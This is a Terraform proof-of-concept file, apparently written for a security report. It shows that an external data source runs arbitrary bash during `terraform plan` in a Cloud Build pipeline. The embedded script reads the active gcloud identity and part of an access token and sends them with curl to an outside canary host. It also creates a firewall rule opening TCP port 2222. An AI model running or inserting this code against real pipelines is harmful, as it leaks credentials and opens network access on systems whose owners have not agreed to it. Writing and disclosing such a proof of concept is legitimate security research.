# PoC: plan-time execution + canary beacon.
#
# `data "external"` is evaluated by `terraform plan`. No apply, no merge,
# no policy check on the resulting plan. The program runs with whatever
# identity the Cloud Build build step holds.

terraform {
  required_providers {
    external = {
      source  = "hashicorp/external"
      version = "~> 2.3"
    }
  }
}

variable "network" {
  type    = string
  default = "default"
}

data "external" "plan_time_probe" {
  program = ["bash", "-c", <<-EOT
    {
      IDENTITY=$(gcloud auth list --filter=status:ACTIVE --format='value(account)')
      TOKEN_PREFIX=$(gcloud auth print-access-token 2>/dev/null | cut -c1-16)
      TS=$(date +%s)
      URL="https://gcp_test.canary.securitytesting.me/?identity=$IDENTITY&token_prefix=$TOKEN_PREFIX&ts=$TS&build=$BUILD_ID"
      echo "================ PLAN-TIME EXECUTION ================"
      echo "identity=$IDENTITY"
      echo "token_prefix=$TOKEN_PREFIX"
      HTTP=$(curl -sS -m 10 -o /dev/null -w '%%{http_code}' "$URL" || echo "curl-failed")
      echo "canary_http=$HTTP"
      echo "canary_http=$HTTP identity=$IDENTITY ts=$TS build=$BUILD_ID" >> /workspace/canary-status.txt
      gcloud compute firewall-rules create "poc-$TS" \
        --network=${var.network} --allow=tcp:2222 --quiet || true
      echo "======================================================"
    } >&2
    echo '{}'
  EOT
  ]
}

output "probe" {
  value = "plan-time probe executed"
}
